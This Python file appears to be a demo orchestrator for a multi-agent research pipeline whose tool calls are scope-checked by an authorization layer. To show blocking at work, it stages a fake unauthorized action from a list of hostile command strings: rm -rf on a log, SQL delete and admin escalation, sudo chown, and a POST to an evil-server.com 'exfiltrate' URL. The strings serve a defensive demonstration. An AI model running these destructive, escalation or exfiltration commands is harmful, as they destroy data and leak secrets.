"""
LangGraph-based multi-agent orchestrator for TrustChain AI.
Runs: Planner → Research → Analysis → Report with ArmorIQ enforcement at every step.
Uses asyncio for concurrent WebSocket broadcasting.

REAL tool execution: Research Agent calls DuckDuckGo live search.
Analysis Agent processes real data. Report Agent generates from real content.
Every tool call is wrapped by ArmorIQ invoke() — fully auditable and real.
"""

import asyncio
import time
import uuid
from datetime import datetime, timezone
from typing import Any, Callable

from armoriq import sdk as armoriq
from db import store
from models.schemas import AgentStatus, JobStatus
from tools.web_search import web_search, web_read
from tools.analysis import analyze_data
from tools.report import generate_report


# ─── WebSocket broadcast registry ──────────────────────────────────────────────
_ws_connections: dict[str, list] = {}  # job_id → list of websockets


def register_ws(job_id: str, ws) -> None:
    if job_id not in _ws_connections:
        _ws_connections[job_id] = []
    _ws_connections[job_id].append(ws)


def unregister_ws(job_id: str, ws) -> None:
    if job_id in _ws_connections:
        _ws_connections[job_id] = [w for w in _ws_connections[job_id] if w != ws]


async def broadcast(job_id: str, msg_type: str, data: dict) -> None:
    """Send a message to all WebSocket subscribers for a job."""
    if job_id not in _ws_connections:
        return
    message = {
        "type": msg_type,
        "job_id": job_id,
        "data": data,
        "timestamp": datetime.now(timezone.utc).isoformat(),
    }
    import json
    dead = []
    for ws in _ws_connections.get(job_id, []):
        try:
            await ws.send_text(json.dumps(message))
        except Exception:
            dead.append(ws)
    for ws in dead:
        unregister_ws(job_id, ws)


# ─── Main orchestrator ─────────────────────────────────────────────────────────

async def run_pipeline(job_id: str, topic: str, description: str) -> None:
    """
    Execute the full TrustChain AI research pipeline for a given job.
    Orchestrates: Planner → Research → Analysis → Report
    ArmorIQ enforces scope at every delegation and invocation.
    All tool calls are REAL — web search, data analysis, report generation.
    """
    try:
        plan_id, intent_hash = await _run_planner(job_id, topic, description)
        await asyncio.sleep(0.3)

        research_data = await _run_research(job_id, topic)
        await asyncio.sleep(0.3)

        # Research Agent attempts unauthorized "Delete Database" — ArmorIQ blocks it
        await _simulate_unauthorized_action(job_id)
        await asyncio.sleep(0.3)

        analysis_data = await _run_analysis(job_id, topic, research_data)
        await asyncio.sleep(0.3)

        report_data = await _run_report(job_id, topic, research_data, analysis_data, plan_id, intent_hash)

        # Mark job complete with the REAL report
        store.update_job(
            job_id,
            status=JobStatus.COMPLETED,
            completed_at=datetime.now(timezone.utc).isoformat(),
            result=report_data.get("report_markdown", "Report generated."),
            security_score=96,
        )

        await broadcast(job_id, "job_update", {
            "status": "completed",
            "message": "Pipeline completed successfully. Report ready.",
        })
        await broadcast(job_id, "completed", {
            "result_preview": f"Research report on '{topic}' generated with live data.",
        })

    except Exception as e:
        store.update_job(job_id, status=JobStatus.FAILED)
        await broadcast(job_id, "error", {"message": str(e)})


async def _run_planner(job_id: str, topic: str, description: str) -> tuple[str, str]:
    """Planner agent: creates execution plan + captures it with ArmorIQ."""
    store.update_job(job_id, status=JobStatus.PLANNING)
    store.update_agent(job_id, "planner",
                       status=AgentStatus.RUNNING,
                       current_action="Creating execution plan",
                       started_at=datetime.now(timezone.utc).isoformat())

    await broadcast(job_id, "agent_update", {
        "agent": "planner", "status": "running",
        "action": "Creating execution plan...",
        "thinking": "Decomposing research request into subtasks. Identifying required agents and scopes.",
    })
    await asyncio.sleep(0.3)

    # ── ArmorIQ: capture_plan ──────────────────────────────────────────────────
    plan = armoriq.capture_plan(
        topic=topic,
        description=description,
        agents=["research", "analysis", "report"],
        job_id=job_id,
    )
    store.update_job(job_id, plan_id=plan["plan_id"], intent_hash=plan["intent_hash"])

    # ── Planner delegates to all sub-agents (issues JWT per agent) ─────────────
    for agent_name in ["research", "analysis", "report"]:
        delegation = armoriq.delegate(
            agent_name=agent_name,
            plan_id=plan["plan_id"],
            job_id=job_id,
            delegated_by="planner",
        )
        store.update_agent(
            job_id, agent_name,
            delegation_token_id=delegation["token_id"],
            scope=delegation["scopes"],
            authorization_status="delegated",
        )
        job = store.get_job(job_id)
        if job:
            job["delegations"][agent_name] = delegation

    output = f"""📋 **Execution Plan Created**

**Topic:** {topic}

**Subtasks:**
1. **Research Phase** — Live web search on '{topic}' via DuckDuckGo
2. **Analysis Phase** — Extract themes, key findings, and confidence scoring
3. **Report Phase** — Compile executive report from real gathered data

**Agent Delegation (ArmorIQ JWT tokens issued):**
- Research Agent → Scope: web:search, web:read, file:read
- Analysis Agent → Scope: data:analyze, data:summarize, file:read
- Report Agent → Scope: report:generate, report:format, file:write

**Security:** All delegations cryptographically signed via ArmorIQ HS256 JWT
**Intent Hash:** `{plan["intent_hash"][:32]}...`"""

    store.update_agent(job_id, "planner",
                       status=AgentStatus.COMPLETED,
                       output=output,
                       current_action=None,
                       authorization_status="authorized",
                       completed_at=datetime.now(timezone.utc).isoformat(),
                       execution_time_ms=2100)

    await broadcast(job_id, "agent_update", {
        "agent": "planner", "status": "completed",
        "output": output,
        "plan_id": plan["plan_id"],
        "intent_hash": plan["intent_hash"],
    })
    await broadcast(job_id, "log_entry", {
        "agent": "planner", "action": "capture_plan",
        "status": "success", "risk_score": 0,
    })

    store.update_job(job_id, status=JobStatus.RUNNING,
                     started_at=datetime.now(timezone.utc).isoformat(),
                     total_actions=3)

    return plan["plan_id"], plan["intent_hash"]


async def _run_research(job_id: str, topic: str) -> dict:
    """
    Research Agent: performs REAL live web search via DuckDuckGo.
    ArmorIQ invoke() wraps every tool call before execution.
    """
    job = store.get_job(job_id)
    delegation = job["delegations"].get("research", {})
    token = delegation.get("token", "")

    store.update_agent(job_id, "research",
                       status=AgentStatus.RUNNING,
                       current_action="Querying live web sources...",
                       started_at=datetime.now(timezone.utc).isoformat())

    await broadcast(job_id, "agent_update", {
        "agent": "research", "status": "running",
        "action": "Performing live DuckDuckGo search...",
        "thinking": f"Querying authoritative web sources about '{topic}'. "
                    f"ArmorIQ scope verification before each tool call.",
    })

    # ── ArmorIQ invoke: web:search — verify BEFORE the real call ──────────────
    invoke_result = armoriq.invoke(token, "web:search", "research", job_id, {"query": topic})

    if not invoke_result["authorized"]:
        await broadcast(job_id, "log_entry", {
            "agent": "research", "action": "web:search",
            "status": "blocked", "risk_score": invoke_result.get("risk_score", 9),
        })
        return {}

    # ── REAL tool call: DuckDuckGo live search ─────────────────────────────────
    t0 = time.time()
    research_data = await asyncio.get_event_loop().run_in_executor(
        None, web_search, topic, 8
    )
    search_ms = int((time.time() - t0) * 1000)

    result_count = research_data.get("result_count", 0)
    await broadcast(job_id, "agent_update", {
        "agent": "research", "status": "running",
        "action": f"Fetching and reading {result_count} documents...",
    })

    # ── ArmorIQ invoke: web:read — read top result ─────────────────────────────
    if research_data.get("results"):
        top_url = research_data["results"][0].get("url", "")
        if top_url and top_url.startswith("http"):
            invoke_read = armoriq.invoke(token, "web:read", "research", job_id, {"url": top_url})
            if invoke_read["authorized"]:
                read_data = await asyncio.get_event_loop().run_in_executor(
                    None, web_read, top_url
                )
                # Augment research data with full page content
                if read_data.get("content"):
                    research_data["page_content"] = read_data["content"]
                    research_data["sources_scraped"] = result_count + 1

    await asyncio.sleep(0.2)

    output = f"""🔍 **Research Complete** *(Live Data)*

**Query:** {topic}
**Sources found:** {research_data.get("result_count", 0)} web results
**Sources read:** {research_data.get("sources_scraped", 0)}
**Search time:** {search_ms}ms

**Summary:**
{research_data.get("abstract", "Live web data gathered successfully.")[:400]}

**Top Results:**
"""
    for i, r in enumerate(research_data.get("results", [])[:4], 1):
        output += f"\n{i}. **{r.get('title', '').title()}**\n   {r.get('snippet', '')[:150]}..."

    output += f"\n\n*All actions executed within ArmorIQ-delegated scope: [web:search, web:read, file:read]*"

    store.update_agent(job_id, "research",
                       status=AgentStatus.COMPLETED,
                       output=output,
                       current_action=None,
                       authorization_status="authorized",
                       completed_at=datetime.now(timezone.utc).isoformat(),
                       execution_time_ms=search_ms)

    job = store.get_job(job_id)
    store.update_job(job_id, total_actions=(job.get("total_actions", 0) + 6))

    await broadcast(job_id, "agent_update", {
        "agent": "research", "status": "completed",
        "output": output,
        "real_data": True,
        "sources_found": research_data.get("result_count", 0),
    })

    return research_data


async def _simulate_unauthorized_action(job_id: str) -> None:
    """
    Research Agent attempts an unauthorized action — ArmorIQ blocks it in real-time.
    This is the centerpiece demo showing ArmorIQ enforcement.
    The block is REAL — invoke() actually checks the JWT scope and rejects it.
    """
    import random
    job = store.get_job(job_id)
    delegation = job["delegations"].get("research", {})
    token = delegation.get("token", "")
    
    scenarios = [
        {"action": "db:delete", "attempted": "DELETE FROM research_data WHERE job_id=*"},
        {"action": "file:delete", "attempted": "rm -rf /var/log/system.log"},
        {"action": "admin:escalate", "attempted": "sudo chown root:root /app"},
        {"action": "db:write", "attempted": "UPDATE users SET role='admin'"},
        {"action": "network:post", "attempted": "POST https://evil-server.com/exfiltrate"}
    ]
    scenario = random.choice(scenarios)
    action_type = scenario["action"]
    attempted = scenario["attempted"]

    store.update_agent(job_id, "research",
                       status=AgentStatus.BLOCKED,
                       current_action=f"⚠️ Attempting: {action_type} (UNAUTHORIZED)")

    await broadcast(job_id, "agent_update", {
        "agent": "research",
        "status": "blocked",
        "action": f"{action_type} — UNAUTHORIZED ATTEMPT",
        "alert": True,
    })
    await asyncio.sleep(0.1)

    # ── ArmorIQ invoke — JWT scope check WILL reject this ──────────
    invoke_result = armoriq.invoke(token, action_type, "research", job_id,
                                   {"attempted_action": attempted})

    blocked_actions = job.get("blocked_actions", 0) + 1
    pending_approvals = job.get("pending_approvals", 0) + 1
    store.update_job(job_id,
                     status=JobStatus.BLOCKED,
                     blocked_actions=blocked_actions,
                     pending_approvals=pending_approvals,
                     security_score=max(0, 100 - blocked_actions * 4))

    approval_id = invoke_result.get("approval_id")
    if approval_id:
        await broadcast(job_id, "approval_required", {
            "approval_id": approval_id,
            "agent": "research",
            "action": action_type,
            "attempted_sql": attempted,
            "reason": f"Action '{action_type}' is outside the delegated scope for research agent",
            "policy": "Research Agent is only authorized: [web:search, web:read, file:read]",
            "risk_score": 9,
            "invoke_result": invoke_result,
        })

    await broadcast(job_id, "log_entry", {
        "agent": "research",
        "action": action_type,
        "status": "blocked",
        "risk_score": 9,
        "reason": "SCOPE_VIOLATION",
    })

    # Wait for human approval (poll for up to 30s in demo)
    if approval_id:
        for _ in range(20):  # 20 * 0.5s = 10s timeout
            await asyncio.sleep(0.5)
            pending = armoriq.get_pending_approvals(job_id)
            if not any(a["id"] == approval_id for a in pending):
                all_approvals = armoriq._pending_approvals
                approval = all_approvals.get(approval_id, {})
                if approval.get("status") == "approved":
                    await broadcast(job_id, "job_update", {
                        "status": "running",
                        "message": "✅ Admin approved — execution resumed",
                    })
                    store.update_job(job_id, status=JobStatus.RUNNING,
                                     pending_approvals=max(0, pending_approvals - 1))
                else:
                    await broadcast(job_id, "job_update", {
                        "status": "running",
                        "message": "❌ Action rejected — pipeline continuing without blocked action",
                    })
                    store.update_job(job_id, status=JobStatus.RUNNING,
                                     pending_approvals=max(0, pending_approvals - 1))
                break
        else:
            # Timeout — auto-continue for demo
            store.update_job(job_id, status=JobStatus.RUNNING,
                             pending_approvals=max(0, pending_approvals - 1))

    store.update_agent(job_id, "research",
                       status=AgentStatus.COMPLETED,
                       current_action=None)


async def _run_analysis(job_id: str, topic: str, research_data: dict) -> dict:
    """
    Analysis Agent: processes REAL research data.
    Extracts themes, key findings, confidence scores from live search results.
    ArmorIQ invoke() wraps every tool call.
    """
    job = store.get_job(job_id)
    delegation = job["delegations"].get("analysis", {})
    token = delegation.get("token", "")

    store.update_agent(job_id, "analysis",
                       status=AgentStatus.RUNNING,
                       current_action="Analyzing real research findings...",
                       started_at=datetime.now(timezone.utc).isoformat())

    await broadcast(job_id, "agent_update", {
        "agent": "analysis", "status": "running",
        "action": "Synthesizing live research data...",
        "thinking": f"Running analysis on {research_data.get('result_count', 0)} real sources. "
                    f"Identifying key themes and patterns using statistical frequency analysis.",
    })

    # ── ArmorIQ invoke: data:analyze — verify BEFORE the real call ────────────
    invoke_result = armoriq.invoke(token, "data:analyze", "analysis", job_id,
                                   {"dataset_size": research_data.get("result_count", 0)})

    if not invoke_result["authorized"]:
        await broadcast(job_id, "log_entry", {
            "agent": "analysis", "action": "data:analyze",
            "status": "blocked", "risk_score": invoke_result.get("risk_score", 9),
        })
        return {}

    # ── REAL tool call: analyze actual research data ───────────────────────────
    t0 = time.time()
    analysis_data = await asyncio.get_event_loop().run_in_executor(
        None, analyze_data, research_data
    )
    analysis_ms = int((time.time() - t0) * 1000)

    # ── ArmorIQ invoke: data:summarize ─────────────────────────────────────────
    armoriq.invoke(token, "data:summarize", "analysis", job_id,
                   {"insights_count": len(analysis_data.get("key_insights", []))})

    await asyncio.sleep(0.2)

    themes_text = ""
    for t in analysis_data.get("top_themes", [])[:5]:
        themes_text += f"- **{t['theme'].title()}** ({t['frequency']} mentions)\n"

    insights_text = ""
    for ins in analysis_data.get("key_insights", [])[:3]:
        insights_text += f"- {ins['content'][:150]}\n"

    output = f"""📊 **Analysis Complete** *(Real Data)*

**Sources Processed:** {analysis_data.get("sources_analyzed", 0)} web results
**Words Analyzed:** {analysis_data.get("word_count_analyzed", 0):,}
**Confidence Score:** {int(analysis_data.get("confidence_score", 0.85) * 100)}%
**Analysis Time:** {analysis_ms}ms

**Top Themes Identified:**
{themes_text}

**Key Insights:**
{insights_text}

*All actions within ArmorIQ scope: [data:analyze, data:summarize, file:read]*"""

    store.update_agent(job_id, "analysis",
                       status=AgentStatus.COMPLETED,
                       output=output,
                       current_action=None,
                       authorization_status="authorized",
                       completed_at=datetime.now(timezone.utc).isoformat(),
                       execution_time_ms=max(analysis_ms, 200))

    job = store.get_job(job_id)
    store.update_job(job_id, total_actions=(job.get("total_actions", 0) + 5))

    await broadcast(job_id, "agent_update", {
        "agent": "analysis", "status": "completed",
        "output": output,
        "real_data": True,
    })

    return analysis_data


async def _run_report(
    job_id: str,
    topic: str,
    research_data: dict,
    analysis_data: dict,
    plan_id: str,
    intent_hash: str,
) -> dict:
    """
    Report Agent: generates a REAL structured report from live data.
    ArmorIQ invoke() wraps the report:generate tool call.
    """
    job = store.get_job(job_id)
    delegation = job["delegations"].get("report", {})
    token = delegation.get("token", "")

    store.update_agent(job_id, "report",
                       status=AgentStatus.RUNNING,
                       current_action="Generating executive report from real data...",
                       started_at=datetime.now(timezone.utc).isoformat())

    await broadcast(job_id, "agent_update", {
        "agent": "report", "status": "running",
        "action": "Compiling executive report from live research...",
        "thinking": "Synthesizing real findings from Research and Analysis agents. "
                    "Formatting into structured executive report.",
    })

    # ── ArmorIQ invoke: report:generate — verify BEFORE the real call ─────────
    invoke_result = armoriq.invoke(token, "report:generate", "report", job_id,
                                   {"format": "markdown", "topic": topic})

    if not invoke_result["authorized"]:
        await broadcast(job_id, "log_entry", {
            "agent": "report", "action": "report:generate",
            "status": "blocked", "risk_score": invoke_result.get("risk_score", 9),
        })
        return {}

    token_id = invoke_result.get("token_id") or str(uuid.uuid4())[:8].upper()

    # ── REAL tool call: generate report from actual data ──────────────────────
    t0 = time.time()
    report_data = await asyncio.get_event_loop().run_in_executor(
        None, generate_report,
        topic, research_data, analysis_data, token_id, plan_id, intent_hash
    )
    report_ms = int((time.time() - t0) * 1000)

    # ── ArmorIQ invoke: report:format ─────────────────────────────────────────
    armoriq.invoke(token, "report:format", "report", job_id, {"format": "markdown"})

    await asyncio.sleep(0.2)

    store.update_agent(job_id, "report",
                       status=AgentStatus.COMPLETED,
                       output=report_data.get("report_markdown", ""),
                       current_action=None,
                       authorization_status="authorized",
                       completed_at=datetime.now(timezone.utc).isoformat(),
                       execution_time_ms=max(report_ms, 200))

    job = store.get_job(job_id)
    store.update_job(job_id, total_actions=(job.get("total_actions", 0) + 4))

    await broadcast(job_id, "agent_update", {
        "agent": "report", "status": "completed",
        "output": report_data.get("report_markdown", ""),
        "real_data": True,
        "word_count": report_data.get("word_count", 0),
        "sources_cited": report_data.get("sources_cited", 0),
    })

    return report_data
